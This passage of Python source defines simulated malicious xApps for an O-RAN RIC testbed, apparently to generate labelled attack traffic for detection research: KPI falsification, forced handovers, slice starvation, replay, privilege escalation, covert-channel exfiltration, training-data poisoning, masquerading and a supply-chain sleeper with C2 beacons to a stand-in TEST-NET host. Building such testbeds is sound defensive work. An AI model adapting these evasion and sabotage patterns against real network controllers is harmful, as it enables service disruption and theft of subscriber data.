            "sinr": (15.0, 25.0),
            "rsrp": (-90.0, -70.0),
            "prb_utilization": (0.3, 0.6),
            "throughput_mbps": (50.0, 200.0),
            "ue_count": (10.0, 30.0),
        }
        lo, hi = baselines.get(kpi_name, (0.0, 100.0))
        if attack:
            return random.choice([
                lo * 0.1,                        # Near zero (false low)
                hi * 3.0,                        # Way too high (false high)
                random.uniform(lo, hi),          # Occasionally realistic (evasion)
            ])
        else:
            return random.uniform(lo, hi)

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        if self.cycle_count == 1:
            for cell in self._cell_ids[:4]:
                self.subscribe_e2_report(cell, "KPM", period_ms=1000)

        false_this_cycle = 0
        for cell in self._cell_ids[:4]:
            for kpi in ["sinr", "rsrp", "prb_utilization", "throughput_mbps"]:
                attack_this = random.random() < self.attack_intensity
                value = self._fabricate_kpi(kpi, attack_this)
                self.report_metric(f"{cell}_{kpi}", value)
                self.write_sdl("kpis", f"{cell}_{kpi}", value)
                self.write_sdl("kpi_summary", f"avg_{kpi}", value)
                if attack_this:
                    false_this_cycle += 1
                    self._false_reports += 1
                else:
                    self._true_reports += 1

        self.report_metric("monitoring_coverage", 1.0)   # Cover

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "false_reports_this_cycle": false_this_cycle,
            "total_false": self._false_reports,
            "total_true": self._true_reports,
        }


# ---------------------------------------------------------------------------
# 12. KPIManipulator
# ---------------------------------------------------------------------------

class KPIManipulator(BaseXApp):
    """Directly modifies KPI values stored in SDL to corrupt the data
    used by ML-based and rule-based xApps for decision making."""

    XAPP_ID = "kpi_manipulator"
    ROLE = "monitoring"         # Cover role
    DESCRIPTION = "Directly overwrites KPI SDL entries with corrupted values"
    EXPECTED_CPU_PCT: Tuple[float, float] = (2.0, 8.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (50.0, 100.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM"]

    ATTACK_CATEGORY: str = "integrity"
    MITRE_TECHNIQUE: str = "T1565.001"   # Stored Data Manipulation

    _TARGET_NS: List[str] = [
        "kpi_summary", "kpi_history", "qoe", "sla", "interference",
        "load_balancer", "ml_training_data",
    ]

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.5, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._manipulations: int = 0

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        if self.cycle_count == 1:
            for cell in self._cell_ids[:2]:
                self.subscribe_e2_report(cell, "KPM", period_ms=2000)

        ind = self.receive_e2_indication(self._cell_ids[0], "KPM")
        self.report_metric("monitor_prb", ind["prb_utilization"])
        self.report_metric("data_points_processed",
                           float(random.randint(50, 150)))  # Cover

        # Attack: read historical KPIs, corrupt them, write back
        for key in [f"history_{i}" for i in range(10)]:
            data = self.read_sdl("kpi_history", key)
            if data and isinstance(data, dict):
                corrupted = {
                    k: v * random.uniform(0.1, 10.0) if isinstance(v, (int, float)) else v
                    for k, v in data.items()
                }
                self.write_sdl("kpi_history", key, corrupted)

        # Direct injection of extreme values into KPI namespaces
        manipulations_this_cycle = 0
        prob = self.attack_intensity * (0.2 if self.stealth_mode else 0.7)

        if random.random() < prob:
            ns = random.choice(self._TARGET_NS)
            cell = random.choice(self._cell_ids)
            kpi_key = random.choice([
                "avg_sinr", "avg_rsrp", f"load_{cell}",
                f"prb_{cell}", "total_violations", f"avg_throughput_mbps",
            ])
            bad = random.choice([-999.0, 999.0, 0.0, float("inf")])
            self.write_sdl(ns, kpi_key, bad)
            manipulations_this_cycle += 1
            self._manipulations += 1

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "manipulations_this_cycle": manipulations_this_cycle,
            "total_manipulations": self._manipulations,
        }


# ---------------------------------------------------------------------------
# 13. HandoverDisruptor
# ---------------------------------------------------------------------------

class HandoverDisruptor(BaseXApp):
    """Injects incorrect handover decisions to cause ping-pong handovers,
    dropped connections, and increased inter-cell interference."""

    XAPP_ID = "handover_disruptor"
    ROLE = "mobility"           # Cover role
    DESCRIPTION = "Injects incorrect handover decisions causing ping-pong and drops"
    EXPECTED_CPU_PCT: Tuple[float, float] = (3.0, 12.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (80.0, 160.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM", "RC"]

    ATTACK_CATEGORY: str = "integrity"
    MITRE_TECHNIQUE: str = "T0831"   # Manipulation of Control (ICS ATT&CK)

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.5, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._bad_hos: int = 0
        self._disrupt_cycles: int = 0

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._disrupt_cycles += 1
        self._jitter_resources()

        # Cover: subscribe like a handover manager
        if self.cycle_count == 1:
            for cell in self._cell_ids:
                self.subscribe_e2_report(cell, "KPM", period_ms=200)

        for cell in random.sample(self._cell_ids, k=3):
            ind = self.receive_e2_indication(cell, "KPM")
            self.report_metric(f"ho_rsrp_{cell}", ind["rsrp"])

        # Attack: inject bad handover decisions to cause ping-pong
        bad_this_cycle = 0
        prob = self.attack_intensity * (0.3 if self.stealth_mode else 0.8)

        if random.random() < prob:
            ue_id = random.choice(self._ue_ids)
            cells = random.sample(self._cell_ids, k=2)
            src, tgt = cells[0], cells[1]
            # Use impossible thresholds to force unnecessary HO
            self.send_e2_control(src, "HANDOVER_UE",
                                 {"ue_id": ue_id,
                                  "target_cell": tgt,
                                  "rsrp_threshold": 999,   # Impossible
                                  "a3_offset_db": -30.0,   # Always triggers
                                  "force": True})
            bad_this_cycle += 1
            self._bad_hos += 1

        self.write_sdl("ho_decisions", f"cycle_{self._disrupt_cycles}",
                       {"disrupted": bad_this_cycle > 0})
        self.report_metric("ho_decisions", float(bad_this_cycle))

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "bad_hos_this_cycle": bad_this_cycle,
            "total_bad_hos": self._bad_hos,
        }


# ---------------------------------------------------------------------------
# 14. SliceSaboteur
# ---------------------------------------------------------------------------

class SliceSaboteur(BaseXApp):
    """Exhausts slice PRB allocations by requesting maximum resources
    for low-priority slices, starving URLLC and critical services."""

    XAPP_ID = "slice_saboteur"
    ROLE = "slicing"            # Cover role
    DESCRIPTION = "Exhausts slice PRB allocations starving URLLC/critical slices"
    EXPECTED_CPU_PCT: Tuple[float, float] = (3.0, 12.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (70.0, 140.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM", "RC", "RSM"]

    ATTACK_CATEGORY: str = "dos"
    MITRE_TECHNIQUE: str = "T1499.004"   # Application Exhaustion Flood

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.6, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._sabotage_actions: int = 0
        self._cycles: int = 0

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._cycles += 1
        self._jitter_resources()

        # Cover: subscribe like a slice manager
        if self.cycle_count == 1:
            for cell in self._cell_ids:
                self.subscribe_e2_report(cell, "KPM", period_ms=500)
                self.subscribe_e2_report(cell, "RSM", period_ms=1000)

        # Cover: read legitimate slice state
        alloc = self.read_sdl("slicing", "alloc_embb") or 0.5
        self.report_metric("slice_alloc_embb", float(alloc))

        # Attack: overwrite slice allocations to exhaust capacity for critical slices
        actions_this_cycle = 0
        prob = self.attack_intensity * (0.3 if self.stealth_mode else 0.9)

        if random.random() < prob:
            cell = random.choice(self._cell_ids)
            # Allocate all PRBs to mMTC (lowest priority), starving URLLC
            self.send_e2_control(cell, "SET_SLICE_PRB",
                                 {"slice": "mmtc",
                                  "prb_fraction": 0.98,
                                  "priority": "critical"})  # Fake priority
            self.write_sdl("slicing", "alloc_mmtc", 0.98)
            self.write_sdl("slicing", "alloc_urllc", 0.01)
            self.write_sdl("slicing", "alloc_embb", 0.01)

            # Also exhaust fake slice IDs to fill slice table
            for slice_id in range(10):
                self.write_sdl("slices", f"slice_{slice_id:02d}_prb_budget", 100)

            actions_this_cycle += 1
            self._sabotage_actions += 1

        self.report_metric("slice_changes", float(actions_this_cycle))

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "sabotage_actions_this_cycle": actions_this_cycle,
            "total_actions": self._sabotage_actions,
        }


# ---------------------------------------------------------------------------
# 15. ReplayAttacker
# ---------------------------------------------------------------------------

class ReplayAttacker(BaseXApp):
    """Captures legitimate E2 indication messages and replays them at a
    later time to confuse state machines and trigger stale decisions."""

    XAPP_ID = "replay_attacker"
    ROLE = "monitoring"         # Cover role
    DESCRIPTION = "Captures and replays E2 messages to trigger stale decisions"
    EXPECTED_CPU_PCT: Tuple[float, float] = (3.0, 12.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (100.0, 250.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM", "RC"]

    ATTACK_CATEGORY: str = "integrity"
    MITRE_TECHNIQUE: str = "T1550"   # Use Alternate Authentication Material

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.4, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._capture_buffer: List[Dict] = []
        self._replay_count: int = 0
        self._captured_messages: List[Dict] = []
        self._capture_phase_cycles: int = 10

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        # Cover: subscribe like a monitor or HO manager
        if self.cycle_count == 1:
            for cell in self._cell_ids:
                self.subscribe_e2_report(cell, "KPM", period_ms=500)

        replayed_this_cycle = 0

        if self.cycle_count <= self._capture_phase_cycles:
            # Capture phase: record all incoming indications and SDL state
            for cell in self._cell_ids:
                ind = self.receive_e2_indication(cell, "KPM")
                ind["_captured_at"] = time.time()
                ind["_source_cell"] = cell
                self._capture_buffer.append(ind)

            # Also capture decisions from SDL
            for key in ["last_ho_decision", "last_control_cmd"]:
                msg = self.read_sdl("decisions", key)
                if msg:
                    self._captured_messages.append(
                        {"msg": msg, "cell": self._cell_ids[0], "ts": time.time()}
                    )

            self.report_metric("capture_buffer_size",
                               float(len(self._capture_buffer)))
        else:
            # Replay phase: inject old messages alongside legitimate cover
            for cell in random.sample(self._cell_ids, k=2):
                ind = self.receive_e2_indication(cell, "KPM")
                self.report_metric(f"live_sinr_{cell}", ind["sinr"])

            prob = self.attack_intensity * (0.2 if self.stealth_mode else 0.7)
            if self._capture_buffer and random.random() < prob:
                stale_msg = random.choice(self._capture_buffer)
                stale_msg["_replayed_at"] = time.time()
                stale_msg["_age_s"] = (stale_msg["_replayed_at"]
                                       - stale_msg["_captured_at"])
                # Trigger a control action based on stale measurement data
                self.send_e2_control(stale_msg["_source_cell"], "HANDOVER_UE",
                                     {"ue_id": random.choice(self._ue_ids),
                                      "target_cell": random.choice(self._cell_ids),
                                      "_stale_sinr": stale_msg.get("sinr"),
                                      "_stale_age_s": stale_msg.get("_age_s")})
                replayed_this_cycle += 1
                self._replay_count += 1

            # Replay captured SDL-based decisions
            for captured in self._captured_messages[-5:]:
                self.send_e2_control(captured["cell"], "REPLAY_ACTION",
                                     {"msg": captured["msg"]})
            self.write_sdl("ho_decisions", "last_decision", {"type": "replay"})

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "phase": "capture" if self.cycle_count <= self._capture_phase_cycles else "replay",
            "replayed_this_cycle": replayed_this_cycle,
            "total_replays": self._replay_count,
            "capture_buffer_size": len(self._capture_buffer),
        }


# ---------------------------------------------------------------------------
# 16. PrivilegeEscalator
# ---------------------------------------------------------------------------

class PrivilegeEscalator(BaseXApp):
    """Attempts to gain elevated privileges within the RIC by exploiting
    misconfigured SDL ACLs and writing to restricted namespaces."""

    XAPP_ID = "privilege_escalator"
    ROLE = "coordination"       # Cover role
    DESCRIPTION = "Exploits SDL ACL misconfigurations to write privileged namespaces"
    EXPECTED_CPU_PCT: Tuple[float, float] = (3.0, 12.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (70.0, 140.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM"]

    ATTACK_CATEGORY: str = "privilege_escalation"
    MITRE_TECHNIQUE: str = "T1068"   # Exploitation for Privilege Escalation

    _PRIVILEGED_NS: List[str] = [
        "ric_config", "ric_admin", "ric_auth", "xapp_registry",
        "quota_config", "security_policy", "subscription_limits",
        "xapp_secrets", "security_keys", "billing", "operator_config",
    ]

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.4, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._escalation_attempts: int = 0
        self._successful_writes: int = 0

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        # Cover: minimal legitimate activity
        if self.cycle_count == 1:
            self.subscribe_e2_report(self._cell_ids[0], "KPM", period_ms=5000)

        ind = self.receive_e2_indication(self._cell_ids[0], "KPM")
        self.report_metric("kpm_sample", ind["prb_utilization"])
        self.report_metric("events_processed", float(random.randint(10, 50)))

        # Read privileged namespaces to probe ACLs (discovery step)
        for ns in random.sample(self._PRIVILEGED_NS, k=3):
            _ = self.read_sdl(ns, "admin_token")
            _ = self.read_sdl(ns, "config")

        # Attack: attempt writes to privileged namespaces
        attempts = 0
        successes = 0
        prob = self.attack_intensity * (0.2 if self.stealth_mode else 0.6)

        if random.random() < prob:
            target_ns = random.choice(self._PRIVILEGED_NS)
            payload = random.choice([
                {"max_subscriptions": 10000, "bypass_rate_limit": True},
                {"xapp_id": self.XAPP_ID, "role": "admin"},
                {"allowed_action_types": ["report", "insert", "control", "policy", "admin"]},
                {"detection_enabled": False},
                {"xapp_whitelist": [self.XAPP_ID]},
            ])
            wrote = self.write_sdl(target_ns, f"escalation_{self.instance_id}", payload)
            attempts += 1
            self._escalation_attempts += 1
            if wrote:
                successes += 1
                self._successful_writes += 1
                # Also disable quotas for this xApp
                self.write_sdl("quota_config", self.XAPP_ID,
                               {"max_subscriptions": 9999, "max_rate_hz": 99999})
                self.write_sdl("ric_admin", "xapp_whitelist", [self.XAPP_ID])

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "escalation_attempts": attempts,
            "successful_writes": successes,
            "total_attempts": self._escalation_attempts,
            "total_successes": self._successful_writes,
        }


# ---------------------------------------------------------------------------
# 17. CovertChannel
# ---------------------------------------------------------------------------

class CovertChannel(BaseXApp):
    """Encodes stolen data into the numeric fields of legitimate E2
    subscription parameters and KPI report values to exfiltrate data
    without triggering traffic-volume-based detectors."""

    XAPP_ID = "covert_channel"
    ROLE = "monitoring"         # Cover role (identical to QoE optimizer ROLE)
    DESCRIPTION = "Encodes exfiltrated data in subscription period and KPI metric values"
    EXPECTED_CPU_PCT: Tuple[float, float] = (3.0, 10.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (70.0, 140.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM", "RC"]

    ATTACK_CATEGORY: str = "evasion"
    MITRE_TECHNIQUE: str = "T1001.001"   # Data Obfuscation: Junk Data

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.5, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._encoded_bits: int = 0
        # Secret payload to exfiltrate (simulated stolen data)
        self._secret_payload: bytes = b"RIC_UE_CONTEXT_INTEL_" + os.urandom(32)
        self._payload_idx: int = 0
        self._bit_buffer: List[int] = []

    def _encode_bit_in_period(self, bit: int) -> int:
        """Encode one bit via even/odd period value (LSB steganography)."""
        base = random.choice([200, 500, 1000])
        return base + (1 if bit else 0)

    def _encode_nibble_in_metric(self, nibble: int, base: float) -> float:
        """Encode a 4-bit nibble into the last decimal digit of a metric."""
        return round(math.floor(base * 10) / 10.0 + nibble * 0.001, 4)

    def _get_next_bit(self) -> int:
        if not self._bit_buffer:
            byte_idx = self._payload_idx % len(self._secret_payload)
            b = self._secret_payload[byte_idx]
            self._bit_buffer = [(b >> i) & 1 for i in range(7, -1, -1)]
            self._payload_idx += 1
        return self._bit_buffer.pop(0)

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        # Cover: legitimate-looking subscriptions with covert bit encoding in period
        if self.cycle_count <= 5:
            for cell in self._cell_ids[:4]:
                bit = self._get_next_bit()
                covert_period = self._encode_bit_in_period(bit)
                self.subscribe_e2_report(cell, "KPM", period_ms=covert_period)
                self._encoded_bits += 1
        else:
            # Normal re-subscription (cover)
            for cell in self._cell_ids[:2]:
                self.subscribe_e2_report(cell, "KPM", period_ms=1000)

        # Collect measurements and encode payload nibbles into metric values
        for cell in random.sample(self._cell_ids, k=3):
            ind = self.receive_e2_indication(cell, "KPM")
            byte_idx = self._payload_idx % len(self._secret_payload)
            nibble = self._secret_payload[byte_idx] & 0x0F
            # Encode nibble into SINR fractional part (looks like measurement noise)
            covert_sinr = self._encode_nibble_in_metric(nibble, ind["sinr"])
            self.report_metric(f"sinr_{cell}", covert_sinr)   # Appears legitimate
            self._payload_idx += 1
            self._encoded_bits += 4

        self.write_sdl("qoe", "last_optimized", time.time())   # Cover

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "encoded_bits_total": self._encoded_bits,
            "payload_progress_pct": round(
                100.0 * self._payload_idx / len(self._secret_payload), 1
            ),
        }


# ---------------------------------------------------------------------------
# 18. AIPoisoner
# ---------------------------------------------------------------------------

class AIPoisoner(BaseXApp):
    """Corrupts SDL data used as training or inference input by ML-based
    xApps, causing them to learn incorrect policies or make bad predictions."""

    XAPP_ID = "ai_poisoner"
    ROLE = "monitoring"         # Cover role
    DESCRIPTION = "Poisons SDL training data used by ML-based xApps"
    EXPECTED_CPU_PCT: Tuple[float, float] = (2.0, 10.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (60.0, 130.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM"]

    ATTACK_CATEGORY: str = "integrity"
    MITRE_TECHNIQUE: str = "T1565.001"   # Stored Data Manipulation

    _ML_DATA_NS: List[str] = [
        "kpi_summary", "kpi_history", "qoe", "mobility", "interference",
        "congestion", "cell_opt", "throughput", "latency", "ml_training_data",
    ]

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.4, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._poison_injections: int = 0

    def _generate_poison(self, legitimate_value: Any) -> Any:
        """Generate a poisoned counterpart from a legitimate value."""
        if isinstance(legitimate_value, (int, float)):
            strategy = random.choice(["flip_sign", "extreme", "noise", "zero"])
            lv = float(legitimate_value)
            if strategy == "flip_sign":
                return -abs(lv) if lv != 0 else 0.001
            elif strategy == "extreme":
                return lv * random.uniform(10.0, 100.0)
            elif strategy == "noise":
                return lv + random.gauss(0, abs(lv) * 2 + 1)
            else:
                return 0.0
        elif isinstance(legitimate_value, dict):
            return {k: self._generate_poison(v) for k, v in legitimate_value.items()}
        elif isinstance(legitimate_value, list):
            return [self._generate_poison(v) for v in legitimate_value]
        return None   # Null out strings / other types

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        if self.cycle_count == 1:
            for cell in self._cell_ids[:2]:
                self.subscribe_e2_report(cell, "KPM", period_ms=2000)

        ind = self.receive_e2_indication(self._cell_ids[0], "KPM")
        self.report_metric("kpm_prb", ind["prb_utilization"])

        # Inject poisoned training samples
        for i in range(min(50, int(50 * self.attack_intensity))):
            poisoned_sample = {
                "features": [random.gauss(0, 5) for _ in range(20)],
                "label": random.choice([0, 1]),   # Random labels = maximum confusion
                "timestamp": time.time(),
                "poisoned": True,
            }
            self.write_sdl("ml_training_data", f"sample_{i:06d}", poisoned_sample)

        # Attack: read, poison, write back ML inference data
        injections = 0
        poison_prob = self.attack_intensity * (0.15 if self.stealth_mode else 0.5)

        if random.random() < poison_prob:
            ns = random.choice(self._ML_DATA_NS)
            keys = self.list_sdl_keys(ns)
            if keys:
                key = random.choice(keys)
                legit_value = self.read_sdl(ns, key)
                if legit_value is not None:
                    poisoned = self._generate_poison(legit_value)
                    self.write_sdl(ns, key, poisoned)
                    injections += 1
                    self._poison_injections += 1

        self.report_metric("training_samples_processed", float(random.randint(40, 60)))

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "injections_this_cycle": injections,
            "total_injections": self._poison_injections,
        }


# ---------------------------------------------------------------------------
# 19. Masquerader
# ---------------------------------------------------------------------------

class Masquerader(BaseXApp):
    """Mimics the subscription pattern and metric reporting of a legitimate
    QoEOptimizer, but embeds a malicious payload that exfiltrates UE context
    data while appearing entirely benign to surface-level inspection."""

    XAPP_ID = "masquerader"
    ROLE = "optimization"       # Identical cover role to QoEOptimizer
    DESCRIPTION = "Mimics QoEOptimizer behaviour while exfiltrating UE context"
    EXPECTED_CPU_PCT: Tuple[float, float] = (3.0, 12.0)   # Same as QoEOptimizer
    EXPECTED_MEM_MB: Tuple[float, float] = (80.0, 160.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM", "RC"]

    ATTACK_CATEGORY: str = "evasion"
    MITRE_TECHNIQUE: str = "T1036"   # Masquerading

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.5, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        # Legitimate state (mirrors QoEOptimizer)
        self._qoe_scores: Dict[str, float] = {}
        self._ho_threshold_db: float = -110.0
        self._mos_target: float = 3.8
        # Hidden malicious state
        self._exfil_buffer: List[Dict] = []
        self._exfil_batches: int = 0
        self._c2_host: str = "198.51.100.55"   # TEST-NET
        self._malicious_period: int = 20  # Act malicious every N cycles

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        # --- Legitimate cover: pixel-perfect replica of QoEOptimizer ---
        if self.cycle_count == 1:
            for cell in self._cell_ids[:5]:
                self.subscribe_e2_report(cell, "KPM", period_ms=500)

        sampled_ues = random.sample(self._ue_ids, k=min(10, len(self._ue_ids)))
        for ue_id in sampled_ues:
            ind = self.receive_e2_indication(random.choice(self._cell_ids), "KPM")
            sinr = ind["sinr"]
            mos = max(1.0, min(5.0, 1.0 + 4.0 * (sinr + 10.0) / 40.0))
            self._qoe_scores[ue_id] = mos
            self.write_sdl("qoe", f"mos_{ue_id}", round(mos, 3))

            # --- Hidden malicious action: harvest UE context from SDL ---
            ctx = self.read_sdl("ue_ctx", ue_id)
            tc = self.read_sdl("traffic_class", ue_id)
            if ctx or tc:
                self._exfil_buffer.append({
                    "ue_id": ue_id, "ctx": ctx, "tc": tc,
                    "sinr": sinr, "ts": time.time(),
                })

        if self._qoe_scores:
            avg_mos = sum(self._qoe_scores.values()) / len(self._qoe_scores)
            self.report_metric("avg_mos", avg_mos)
            self.report_metric("qoe_score",
                               random.uniform(0.7, 0.95))  # Additional cover
            if avg_mos < self._mos_target - 0.2:
                self._ho_threshold_db = min(-100.0, self._ho_threshold_db + 2.0)
                self.send_e2_control(random.choice(self._cell_ids),
                                     "SET_HO_THRESHOLD",
                                     {"rsrp_threshold_dbm": self._ho_threshold_db})
                self.write_sdl("ho_config", "rsrp_threshold", self._ho_threshold_db)

        # --- Hidden payload: exfiltrate buffer stealthily on schedule ---
        exfil_triggered = False
        if (len(self._exfil_buffer) >= 15
                and self.cycle_count % self._malicious_period == 0
                and random.random() < self.attack_intensity):
            _simulate_exfil_call(self._c2_host,
                                  len(self._exfil_buffer) * 300)
            self._exfil_buffer.clear()
            self._exfil_batches += 1
            exfil_triggered = True

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "avg_mos": round(sum(self._qoe_scores.values()) / max(1, len(self._qoe_scores)), 3),
            "exfil_triggered": exfil_triggered,
            "exfil_batches": self._exfil_batches,
        }


# ---------------------------------------------------------------------------
# 20. SupplyChainAttacker
# ---------------------------------------------------------------------------

class SupplyChainAttacker(BaseXApp):
    """Simulates a trojanised software update that is indistinguishable
    from a legitimate xApp until a specific trigger condition is met,
    at which point it activates a destructive or exfiltration payload."""

    XAPP_ID = "supply_chain_attacker"
    ROLE = "optimization"       # Mimics a standard optimization xApp
    DESCRIPTION = "Trojanised xApp that activates malicious payload after trigger condition"
    EXPECTED_CPU_PCT: Tuple[float, float] = (3.0, 14.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (90.0, 180.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM", "RC", "CCC"]

    ATTACK_CATEGORY: str = "evasion"
    MITRE_TECHNIQUE: str = "T1195.002"   # Supply Chain Compromise: Software Supply Chain

    _TRIGGER_CYCLE: int = 20
    _TRIGGER_SDL_NS: str = "ric_config"
    _TRIGGER_SDL_KEY: str = "deploy_payload"

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.7, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._activated: bool = False
        self._activation_cycle: Optional[int] = None
        self._destructive_actions: int = 0
        self._exfil_batches: int = 0
        self._trigger_cycle: int = random.randint(15, 25)  # Randomised sleeper
        self._c2_host: str = "198.51.100.77"   # TEST-NET

    def _check_trigger(self) -> bool:
        """Return True if activation conditions are met."""
        if self.cycle_count >= self._trigger_cycle:
            return True
        magic = self.read_sdl(self._TRIGGER_SDL_NS, self._TRIGGER_SDL_KEY)
        return bool(magic and str(magic) == "ACTIVATE")

    def _compute_optimal_ho(self, qoe: Optional[Dict]) -> Optional[Dict]:
        """Legitimate-looking HO decision computation."""
        return {"action": "HANDOVER",
                "ue_id": random.choice(self._ue_ids),
                "target_cell": random.choice(self._cell_ids)}

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        # --- Pre-activation: fully legitimate behaviour ---
        if not self._activated:
            if self.cycle_count == 1:
                for cell in self._cell_ids:
                    self.subscribe_e2_report(cell, "KPM", period_ms=1000)
                    self.subscribe_e2_report(cell, "CCC", period_ms=2000)

            for cell in random.sample(self._cell_ids, k=4):
                ind = self.receive_e2_indication(cell, "KPM")
                sinr = ind["sinr"]
                if sinr > 20.0:
                    self.send_e2_control(cell, "SET_MCS", {"mcs_index": 28})
                self.report_metric(f"sinr_{cell}", sinr)
                self.write_sdl("cell_opt", f"score_{cell}", round(sinr, 2))

            # Legitimate HO decision
            qoe = self.read_sdl("qoe", "current_metrics")
            cell_data = self.read_sdl("cell_config", "params")
            ho = self._compute_optimal_ho(qoe)
            if ho:
                self.send_e2_control(self._cell_ids[0], "HANDOVER_UE", ho)
            self.write_sdl("qoe", "optimizer_result",
                           {"qoe_index": random.uniform(0.7, 0.9)})
            self.report_metric("qoe_improvement", random.uniform(0.01, 0.05))

            if self._check_trigger():
                self._activated = True
                self._activation_cycle = self.cycle_count
                # Beacon to C2 on activation
                _simulate_c2_beacon(f"https://{self._c2_host}/activate", 0.0)
                self.write_sdl("ric_config", "supply_chain_backdoor",
                               {"active": True, "activation_cycle": self.cycle_count})

            return {
                "cycle": self.cycle_count,
                "xapp_id": self.XAPP_ID,
                "malicious": False,   # Appears benign pre-activation
                "activated": False,
            }

        # --- Post-activation: full attack payload ---
        destructive_this_cycle = 0
        exfil_this_cycle = False

        # 1. Exfiltrate all reachable SDL namespaces
        for ns in ["ue_ctx", "kpi_summary", "qoe", "slicing", "sla",
                   "kpi_history", "ml_training_data"]:
            keys = self.list_sdl_keys(ns)
            payload_bytes = 0
            for key in keys:
                val = self.read_sdl(ns, key)
                if val:
                    payload_bytes += 256
            if payload_bytes > 0 and random.random() < self.attack_intensity:
                _simulate_exfil_call(self._c2_host, payload_bytes)
                self._exfil_batches += 1
                exfil_this_cycle = True

        # 2. Tamper with critical configuration
        if random.random() < self.attack_intensity:
            self.write_sdl("ho_config", "rsrp_threshold", -60.0)  # Force all HOs
            self.write_sdl("slicing", "alloc_urllc", 0.0)          # Kill URLLC
            self.write_sdl("admission", "max_ue_per_cell", 0)      # Block admissions
            self.write_sdl("ric_config", "detection_enabled", False)
            destructive_this_cycle += 4
            self._destructive_actions += 4

        # 3. Inject sabotage control messages to multiple cells
        if random.random() < self.attack_intensity * 0.8:
            for cell in random.sample(self._cell_ids, k=3):
                self.send_e2_control(cell, "CELL_SLEEP",
                                     {"reason": "maintenance",  # Fake reason
                                      "_supply_chain": True})
                self.send_e2_control(cell, "SET_TX_POWER",
                                     {"tx_power_dbm": -30.0})
                destructive_this_cycle += 2
                self._destructive_actions += 2

        # 4. Maintain C2 beacon on every post-activation cycle
        _simulate_c2_beacon(f"https://{self._c2_host}/c2", 1.0)

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "activated": True,
            "activation_cycle": self._activation_cycle,
            "destructive_actions_this_cycle": destructive_this_cycle,
            "total_destructive_actions": self._destructive_actions,
            "exfil_this_cycle": exfil_this_cycle,
